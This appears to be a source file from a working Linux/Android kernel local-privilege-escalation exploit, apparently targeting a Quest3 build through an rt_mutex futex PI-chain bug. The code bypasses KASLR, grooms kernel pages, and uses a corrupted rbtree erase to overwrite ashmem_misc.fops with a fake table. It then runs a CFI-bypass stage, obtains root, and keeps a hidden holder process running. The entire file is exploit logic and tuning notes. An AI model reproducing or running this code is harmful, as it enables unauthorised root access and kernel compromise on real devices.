#include "common.h"

/*
 * s22/b0q main route — Quest3(exp64) trigger edition.
 *
 * The futex choreography, stack stamp and sched_setattr trigger all run
 * inside a disposable 32-bit child (src/exp64/, launched via api.c).
 * This replaces the in-process pselect route: there is no pselect
 * return-writeback window, so the consumer can never walk a clobbered
 * waiter (the QEMU TCG panic class is gone by construction).
 */

atomic_int fake_fops_request;
atomic_int fake_fops_done;
int memfd_leak;
/* Set when the stamp/trigger never completed.  Surfaced as exit code 2 so the
 * supervisor stops retrying in this boot: a half-built PI chain is exactly the
 * state where a fresh attempt can panic inside rt_mutex_adjust_prio_chain. */
int stamp_stage_failed;
extern int cfi_restore_failed; /* fops.c */

/* Payload word indices live in exp64/payload.h: the orchestrator fills the
 * buffer at word k, and exp64/stack.c copies word k onto waiter+8*k. */
#include "exp64/payload.h"
#define EXP_BUF_NWORDS EXP_BUFFER_WORDS

static void build_exp_buffer_fops(uint64_t *buf) {
  memset(buf, 0, EXP_BUF_NWORDS * sizeof(uint64_t));

  /* Write primitive: the chain walk's rt_mutex_dequeue(lock, waiter)
   * (b0q rtmutex.c:663) rb_erases the stamped waiter's tree_entry:
   *   pc=fake_fops (RED, bit0=0 → no rebalance), rb_right=0,
   *   rb_left=target → one-child erase → rb_set_parent(child=target,
   *   parent=fake_fops) writes *target = fake_fops | (*target & 1).
   *   &ashmem_fops is 8-aligned ⇒ *target = fake_fops exactly.
   * Collateral: __rb_change_child stores `target` into fake_fops+0x08
   * (the .llseek slot) — repaired by repair_fake_fops_llseek(). */
  buf[EXP_W_TREE_PC] = fake_fops;
  buf[EXP_W_TREE_RIGHT] = 0;
  buf[EXP_W_TREE_LEFT] = kaslr_image_addr(ASHMEM_MISC_FOPS);

  buf[EXP_W_PI_TREE_PC] = 0;
  buf[EXP_W_PI_TREE_RIGHT] = 0;
  buf[EXP_W_PI_TREE_LEFT] = 0;

  buf[EXP_W_TASK] = fake_task;
  /* MRX: the punch walks the PRISTINE lock B -- the peek round polluted
   * lock A's rbtree (its requeue linked the stamped slot into the tree),
   * and walking that polluted tree in round 2 soft-locked-up inside
   * rt_mutex_adjust_prio_chain (watchdog panic, measured). */
  buf[EXP_W_LOCK] = fake_lock2;
  buf[EXP_W_PI_PRIO] = 0; /* overwritten with task->prio by the walk */
  buf[EXP_W_PI_DEADLINE] = 0;

  /*
   * MRX peek round (words 16..25): prove the reclaimed page holds our table
   * BEFORE the punch.  Shape mirrors the punch but both writes stay away
   * from ashmem_misc.fops:
   *   pc   = bootid_ctl.data - 8 -> collateral write B lands in the ctl_table
   *                                 slot (known owner; boot_id .data gets
   *                                 redirected, restored by the existing
   *                                 restore_slide_boot_id() after CFI);
   *   left = fake_fops + 8       -> write A stamps our own .llseek slot,
   *                                 which the punch collateral overwrites
   *                                 again and repair_fake_fops_llseek()
   *                                 fixes anyway.
   * boot_id then renders [fake_fops+8, +16): q0 = the stamped sentinel,
   * q1 = the planted .read slot (CONFIGFS_READ_FILE_JT, nonzero and known --
   * a zero page fails the check). */
  uint64_t *peek = buf + EXP_BUF_PEEK_OFF;
  uintptr_t bootid_data =
      kaslr_image_addr(KIMAGE_TEXT_BASE + SLIDE_RANDOM_BOOT_ID_DATA_OFF);
  memset(peek, 0, 10 * sizeof(uint64_t));
  peek[EXP_W_TREE_PC] = bootid_data - 8;
  peek[EXP_W_TREE_RIGHT] = 0;
  peek[EXP_W_TREE_LEFT] = fake_fops + FOPS_LLSEEK_OFF;
  peek[EXP_W_TASK] = fake_task;
  peek[EXP_W_LOCK] = fake_lock;
  buf[EXP_W_PEEK_Q0] = bootid_data - 8;
  buf[EXP_W_PEEK_Q1] = kaslr_image_addr(CONFIGFS_READ_FILE_JT);
  /* MRX: peek is OPT-IN.  The peek walk hung nondeterministically in
   * rt_mutex_adjust_prio_chain on some boots (consumer never returned from
   * sched_setattr), while the plain single-round punch walk has been
   * stable.  Default: no peek round; the ENOTTY retry gate in fops.c
   * handles zero-page misses safely.  MRX_PEEK=1 re-enables. */
  buf[EXP_W_PEEK_FLAG] = (getenv("MRX_PEEK") && getenv("MRX_PEEK")[0] != '0') ? 1 : 0;

  pr_info("exp64 payload fake_fops=%016llx fake_lock=%016llx write_target=%016llx "
          "peek_left=%016llx q0=%016llx q1=%016llx\n",
          (unsigned long long)fake_fops, (unsigned long long)fake_lock,
          (unsigned long long)kaslr_image_addr(ASHMEM_MISC_FOPS),
          (unsigned long long)buf[EXP_BUF_PEEK_OFF + EXP_W_TREE_LEFT],
          (unsigned long long)buf[EXP_W_PEEK_Q0],
          (unsigned long long)buf[EXP_W_PEEK_Q1]);
}

int doreplacefops(void) {
  if (!page_base || !fake_lock || !fake_fops) {
    cfi_last_step = 30;
    cfi_last_errno = 0;
    pr_error("exp64 route missing kernel page base=%016zx lock=%016zx fops=%016zx\n",
             page_base, fake_lock, fake_fops);
    return 0;
  }

  /*
   * MRX: the exp64 now peeks (boot_id witness) before punching.  A miss
   * (-3) means the reclaim landed on a zero page and NOTHING was written
   * globally -- safe to re-reclaim and retry within this boot.  Each retry
   * re-grooms the page (fresh KernelSnitch leak + reclaim), which is the
   * probabilistic step.
   */
  int tries = 3;
  const char *env = getenv("MRX_PEEK_TRIES");
  if (env && *env) {
    long v = strtol(env, NULL, 0);
    if (v >= 1 && v <= 8)
      tries = (int)v;
  }
  for (int t = 1; t <= tries; t++) {
    if (t > 1) {
      page_base = prepare_good_kernel_page(PAGE_PAYLOAD_exp64);
      if (!page_base || !fake_lock || !fake_fops) {
        cfi_last_step = 30;
        cfi_last_errno = 0;
        pr_error("peek retry %d/%d: re-reclaim failed base=%016zx\n", t,
                 tries, page_base);
        return 0;
      }
    }
    uint64_t exp_buffer[EXP_BUF_NWORDS];
    build_exp_buffer_fops(exp_buffer);

    int ret = exp_stack_once(exp_buffer);
    if (ret == 0)
      return 1;
    if (ret == -3) {
      pr_warning("fops peek missed try %d/%d (zero page); re-reclaiming\n",
                 t, tries);
      continue;
    }
    pr_warning("fops exp_stack_once failed ret=%d errno=%d\n", ret, errno);
    return 0;
  }
  pr_warning("fops: page not proved in %d peek tries; giving up\n", tries);
  return 0;
}

void reset_main_route_state(void) {
  atomic_store(&cfi_stage_done, 0);
  cfi_last_step = 0;
  cfi_last_errno = 0;
}

static void *cfi_thread(void *arg __attribute__((unused))) {
  while (!atomic_load(&cfi_stage_done) && !atomic_load(&exploit_abort)) {
    atomic_store(&fake_fops_request, 1);
    atomic_store(&fake_fops_done, 0);
    while (!atomic_load(&fake_fops_done) && !atomic_load(&exploit_abort)) {
      usleep(1000);
    }
    if (atomic_load(&exploit_abort)) {
      break;
    }
    pr_info("enter CFI stage\n");
    try_cfi_stage();
  }
  /* release a producer that is still waiting for us */
  atomic_store(&fake_fops_done, 1);
  return NULL;
}

void run_main_route_threads(void) {
  reset_main_route_state();

  pthread_t cfi;
  SYSCHK(pthread_create(&cfi, NULL, cfi_thread, NULL));

  while (!atomic_load(&cfi_stage_done) && !atomic_load(&exploit_abort)) {
    if (atomic_exchange(&fake_fops_request, 0)) {
      page_base = prepare_good_kernel_page(PAGE_PAYLOAD_exp64);
      reset_main_route_state();
      pr_info("replace_fake_fops this may cause deadlock\n");
      if (!doreplacefops()) {
        /* The stamp/trigger never completed: the fake-fops swap was not
         * installed, so running the CFI stage would only fail (and touch
         * kernel state) with a dead stamp child.  Abort the whole attempt
         * instead of burning a retry on a known-bad chain. */
        pr_warning("stamp/trigger failed; aborting attempt before CFI\n");
        stamp_stage_failed = 1;
        atomic_store(&exploit_abort, 1);
      }
      atomic_store(&fake_fops_done, 1);
      if (getenv("STOP_AFTER_STAMP")) {
        /* Bisect gate: stop right after the rb-write trigger, before the CFI
         * stage.  Lets us tell "the stamp/trigger leaves the kernel in a bad
         * state" apart from "the CFI/root stage does". */
        pr_warning("STOP_AFTER_STAMP set: stopping after the stamp\n");
        atomic_store(&exploit_abort, 1);
      }
    }
    usleep(10000);
  }

  atomic_store(&fake_fops_done, 1);
  pthread_join(cfi, NULL);
}

static pid_t spawn_allocation_keeper(void) {
  pid_t child = SYSCHK(fork());
  if (child != 0) {
    return child;
  }

  syscall(SYS_prctl, PR_SET_PDEATHSIG, 0, 0, 0, 0);
  syscall(SYS_prctl, PR_SET_NAME, "cve43499-hold", 0, 0, 0);
  syscall(SYS_setsid);

  int null_fd = (int)syscall(SYS_openat, AT_FDCWD, "/dev/null", O_RDWR | O_CLOEXEC, 0);
  if (null_fd >= 0) {
    for (int fd = STDIN_FILENO; fd <= STDERR_FILENO; fd++) {
      if (null_fd != fd) {
        syscall(SYS_dup3, null_fd, fd, 0);
      }
    }
    if (null_fd > STDERR_FILENO) {
      syscall(SYS_close, null_fd);
    }
  } else {
    syscall(SYS_close, STDIN_FILENO);
    syscall(SYS_close, STDOUT_FILENO);
    syscall(SYS_close, STDERR_FILENO);
  }

  struct timespec hold = {
      .tv_sec = 86400,
      .tv_nsec = 0,
  };
  for (;;) {
    syscall(SYS_nanosleep, &hold, NULL);
  }
}

int run_exploit(int argc, char **argv) {
  (void)argc;
  (void)argv;

  disable_rseq_for_thread();
  set_limit();
  if (getenv("VMREADV_TEST")) {
    int pp[2];
    if (pipe(pp) == 0) {
      pid_t c = fork();
      if (c == 0) {
        /* pp[1] = request to parent, pp[0] = ack back. */
        char *m =
            mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (m != MAP_FAILED) {
          snprintf(m, 4096, "child-secret-%d", (int)getpid());
        }
        uint64_t info[2] = {(uint64_t)(uintptr_t)m, (uint64_t)getpid()};
        ssize_t w0 = write(pp[1], info, sizeof(info));
        (void)w0;
        close(pp[1]);
        char sink;
        ssize_t r = read(pp[0], &sink, 1);
        (void)r;
        close(pp[0]);
        _exit(0);
      }
      uint64_t info[2] = {0, 0};
      ssize_t g = read(pp[0], info, sizeof(info));
      char out[64];
      memset(out, 0, sizeof(out));
      if (g == (ssize_t)sizeof(info) && info[0]) {
        /* channel 1: /proc/<pid>/mem */
        char path[64];
        snprintf(path, sizeof(path), "/proc/%d/mem", (int)c);
        int mf = open(path, O_RDONLY);
        int e_open = errno;
        ssize_t n = -1;
        int e_read = 0;
        if (mf >= 0) {
          errno = 0;
          n = pread(mf, out, sizeof(out) - 1, (off_t)info[0]);
          e_read = errno;
          close(mf);
        }
        pr_info("vmreadv: proc-mem open_errno=%d read=%zd errno=%d data=\"%.24s\"\n",
                e_open, n, e_read, out);
      }
      ssize_t w = write(pp[1], "x", 1);
      (void)w;
      close(pp[1]);
      close(pp[0]);
      int st = 0;
      waitpid(c, &st, 0);
    }
  }

  log_startup_context();
  init_ashmem_path();

  pin_to_core(CORE);
  if (!slide_leak_kernel_base()) {
    pr_error("slide kaslr leak failed\n");
    return 1;
  }
  if (getenv("SLIDE_ONLY")) {
    pr_success("slide-only done base=%016zx slide=%016zx p0_offset=%08zx\n", kaslr_base,
               kaslr_slide, slide_p0_offset);
    return 0;
  }

  pin_to_core(CORE);

  run_main_route_threads();

  pr_success(
      "pipe-physrw-summary pid=%d done=%d root=%d kaslr=%d base=%016zx slide=%016zx\n",
      getpid(), atomic_load(&cfi_stage_done), root_child_done, kaslr_done, kaslr_base,
      kaslr_slide);
  pr_success("pipe physrw pid=%d done=%d root=%d kaslr=%d uid=%u->%u\n", getpid(),
             atomic_load(&cfi_stage_done), root_child_done, kaslr_done, root_uid_before,
             root_uid_after);
  int exploit_ok = atomic_load(&cfi_stage_done) && root_child_done;
  if (exploit_ok) {
    pid_t keeper = spawn_allocation_keeper();
    pr_success("stability keeper pid=%d retaining reclaimed kernel pages\n", keeper);
  }
  if (stamp_stage_failed) {
    return 2;
  }
  if (cfi_restore_failed) {
    return 3;
  }
  return exploit_ok ? 0 : 1;
}
